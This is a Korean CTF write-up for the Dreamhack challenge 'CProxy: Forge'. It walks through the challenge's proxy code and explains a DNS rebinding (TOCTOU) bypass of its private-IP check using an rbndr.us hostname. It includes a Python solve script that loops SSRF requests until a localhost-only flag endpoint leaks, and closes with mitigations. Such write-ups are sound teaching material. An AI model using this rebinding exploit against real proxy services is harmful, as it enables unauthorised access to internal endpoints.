# CProxy: Forge

https://dreamhack.io/wargame/challenges/678


## 문제 분석

```javascript
app.use(session({
	secret: SESSION_SECRET,
	resave: true,
	saveUninitialized: true
}));
app.use(express.urlencoded());

const requireAuth = async (req, res, next) => {
    if (req.session.uid !== undefined) {
        next();
    } else {
        res.redirect('/auth');
    }
};

const requireLocal = async (req, res, next) => {
    if (req.socket.remoteAddress === '127.0.0.1') {
        next();
    } else {
        res.sendStatus(403);
    }
}

const hashKey = (key) => {
    return crypto.createHash('sha256').update(key).digest('hex');
};


app.get('/proxy', requireAuth, async (req, res, next) => {
    const {scheme, host, port, path} = req.query;
    
    const url = await net.buildUrl(scheme, host, port, path, bypassDns=true);
    const cacheKey = url ? hashKey(url) : undefined;
    const cachedRes = url ? cache.get(cacheKey) : undefined;

    if (cachedRes === undefined) {
        req.cacheKey = cacheKey;
        next();
    } else {
        net.sendResponse(res, cachedRes);
    }
}, async (req, res) => {
    const param = {};
    for (c of ['scheme', 'host', 'port', 'path']) {
        param[c] = req.param(c);
    }
    const {scheme, host, port, path} = param;

    const url = await net.buildUrl(scheme, host, port, path);
    if (url === undefined) {
        return res.sendStatus(404);
    }

    const proxyRes = await net.get(url);
    if (proxyRes === undefined) {
        return res.sendStatus(404);
    }

    net.sendResponse(res, proxyRes);
    delete proxyRes.headers['set-cookie'];
    await db.insertResponse(req.session.uid, proxyRes);
    cache.set(req.cacheKey, proxyRes);
});

app.get('/api/history', requireAuth, async (req, res) => {
    const result = await db.getResponseMulti(req.session.uid);
    const filtered = result.map(({ rid, res: { status, url } }) => ({ rid, res: { status, url } }));
    return res.send(filtered);
});

app.get('/api/history/:rid(\\d+)', requireAuth, async (req, res) => {
    const rid = parseInt(req.params.rid, 10);
    const result = await db.getResponse(req.session.uid, rid);
    if (result === undefined) {
        return res.sendStatus(404);
    } else {
        return res.send(result);
    }
});

app.get('/api/local/flag', requireLocal, async (req, res) => {
    return res.send(await fs.readFile('/flag_forge', { encoding: 'ascii' }));
});

app.listen(port, '0.0.0.0', () => {
  console.log(`CProxy is live on port ${port}!`)
});

```

```js
const dns = require('dns/promises');
const axios = require('axios');

dns.setServers([
    '1.1.1.1',
    '8.8.8.8',
]);

function isPrivateIP(ip) {
    var s = ip.split('.').map(x => parseInt(x, 10));
    return s[0] === 10 ||                               // 10.0.0.0/8
        (s[0] === 172 && s[1] >= 16 && s[1] < 32) ||    // 172.16.0.0/12
        (s[0] === 192 && s[1] === 168) ||               // 192.168.0.0/16
        s[0] === 127 ||                                 // 127.0.0.0/8
        ip === '0.0.0.0';                               // 0.0.0.0/32
}

async function isSafeHost(host) {
    if (!/^[A-Za-z0-9.]+$/.test(host)) {
        return false;
    }
    try {
        const address = await dns.resolve4(host);
        return address.every(addr => !isPrivateIP(addr));
    } catch {
        return false;
    }
}

async function buildUrl(scheme, host, port, path, bypassDns=false) {
    // Watchdog proxy endpoint allowlist
    if (scheme === 'http' && host === 'cproxy' &&
        port === '8080' && path === '/api/ping') {
        return 'http://cproxy:8080/api/ping';
    }
    
    if ((scheme !== 'http' && scheme !== 'https') ||
        typeof host !== 'string' ||
        typeof port !== 'string' ||
        typeof path !== 'string' ||
        (!bypassDns && !await isSafeHost(host))) {
        return;
    }

    let url = `${scheme}://${host}`;

    if (port === '') {
        port = scheme === 'http' ? '80' : '443';
    }
    const intPort = parseInt(port, 10);
    if (intPort === NaN || intPort < 0 || intPort >= 0x10000) {
        return;
    }
    url += `:${intPort}`;

    if (!path.startsWith('/')) {
        path = '/' + path;
    }
    url += path;
    
    return url
}

async function get(url) {
    try {
        const aborter = new AbortController();
        setTimeout(() => aborter.abort(), 5000);

        const res = await axios.get(url, {
            maxRedirects: 0,
            signal: aborter.signal,
            validateStatus: _ => true
        });

        return (
            ({ status, statusText, headers, data }) => ({ status, statusText, headers: headers.toJSON(), data, url })
        )(res);
    } catch {
        return;
    }
}

function sendResponse(res, { status, statusText, headers, data }) {
    res.statusMessage = statusText;
    res.status(status);
    res.header(headers);
    res.send(data);
}

module.exports = {
    buildUrl,
    get,
    sendResponse,
};

```

## 공격 목표

```javascript
app.get('/api/local/flag', requireLocal, async (req, res) => {
    return res.send(await fs.readFile('/flag_forge', { encoding: 'ascii' }));
});
```

플래그는 `/api/local/flag` 엔드포인트에서 `/flag_forge` 파일을 읽어 반환합니다.

`requireLocal` 미들웨어는 `req.socket.remoteAddress === '127.0.0.1'`인 요청만 허용하므로 외부에서 직접 접근할 수 없습니다. 따라서 인증된 사용자가 접근할 수 있는 `/proxy` 엔드포인트의 SSRF 취약점을 통해 서버가 스스로 `127.0.0.1`에 요청을 보내도록 유도해야 합니다.

---

## 취약점 분석

### 방어 로직과 허점 (`net.js`)

```javascript
async function isSafeHost(host) {
    if (!/^[A-Za-z0-9.]+$/.test(host)) return false;
    const address = await dns.resolve4(host);
    return address.every(addr => !isPrivateIP(addr));
}

async function buildUrl(..., bypassDns=false) {
    ...
    (!bypassDns && !await isSafeHost(host)) // 호스트 검사
    return `${scheme}://${host}:${port}${path}`;
}

async function get(url) {
    const res = await axios.get(url, ...);
}
```

isSafeHost()에서 DNS 조회된 IP와 axios.get()으로 요청을 보낼 때 내부적으로 DNS 조회된 IP가 다른 TOCTOU (Time-of-Check to Time-of-Use) 버그가 발생할 수 있다. 전자에서는 외부망, 후자에서는 127.0.0.1로 조회된다면 내부망 검증을 통과하여 요청을 보낼 수 있다. 이러한 공격 기법을 DNS Rebinding이라 합니다.

### `rbndr.us`를 이용한 우회

`hex(ip1).hex(ip2).rbndr.us` 형식의 도메인은 질의할 때마다 두 IP 주소를 번갈아 반환합니다.


```text
7f000001.ffffffff.rbndr.us
```

* `7f000001`은 `127.0.0.1`에 해당합니다.


위 도메인을 이용하여 서비스로 요청을 보내면 검증 시 255.255.255.255로, 요청 시 127.0.0.1으로 조회되는 경우 플래그를 획득할 수 있습니다. DNS 캐시 서버가 없다는 가정 하에 각 시도가 성공할 확률은 1/4입니다.

---

## 익스플로잇

### 풀이 코드

```python
import requests

url = "http://host3.dreamhack.games:XXXXX"   # 인스턴스 주소
s = requests.Session()

# 1. 회원가입 및 로그인
s.post(url + "/auth", data={"id": "attacker1", "pw": "1234", "register": ""})
s.post(url + "/auth", data={"id": "attacker1", "pw": "1234"})

rebind = "7f000001.ffffffff.rbndr.us"

# 2. DNS 리바인딩이 성공할 때까지 요청 반복
while True:
    r = s.get(url + "/proxy", params={
        "scheme": "http",
        "host":   rebind,
        "port":   "8080",
        "path":   "/api/local/flag",
    })
    print(r.status_code, r.text[:100])
    if "DH{" in r.text:
        print("FLAG:", r.text)
        break
```

요청이 성공하면 응답 본문으로 플래그가 반환되며, 동시에 `db.insertResponse()`가 실행되어 계정의 히스토리(`/api/history/1`)에도 응답이 저장됩니다.

---

## 적용 시 고려해야 할 점

1. **검증된 IP로의 직접 연결**: `dns.resolve4()`로 검증한 IP 주소를 변수에 고정한 뒤, 실제 HTTP 요청은 호스트명 대신 해당 IP로 직접 전송하고 `Host` 헤더만 원본 호스트명으로 지정해야 DNS 리바인딩을 방지할 수 있습니다.
2. **리다이렉트 차단**: 검증을 통과한 외부 서버가 `127.0.0.1`로 리다이렉트 응답을 보낼 수 있으므로 `axios.get()` 호출 시 리다이렉트를 비활성화하거나 리다이렉트 대상마다 동일한 IP 검증을 적용해야 합니다.

---

## 결론

이 문제는 호스트 검증 단계의 `dns.resolve4()`와 실제 요청 단계의 `dns.lookup()`이 분리되어 발생할 수 있는 DNS 리바인딩 취약점을 다룹니다. 검증 시점의 DNS 응답과 연결 시점의 DNS 응답이 일치한다는 보장이 없으므로, 프록시 기능 구현 시 검증한 IP 주소를 요청 단계까지 그대로 유지해야 SSRF 우회를 막을 수 있습니다.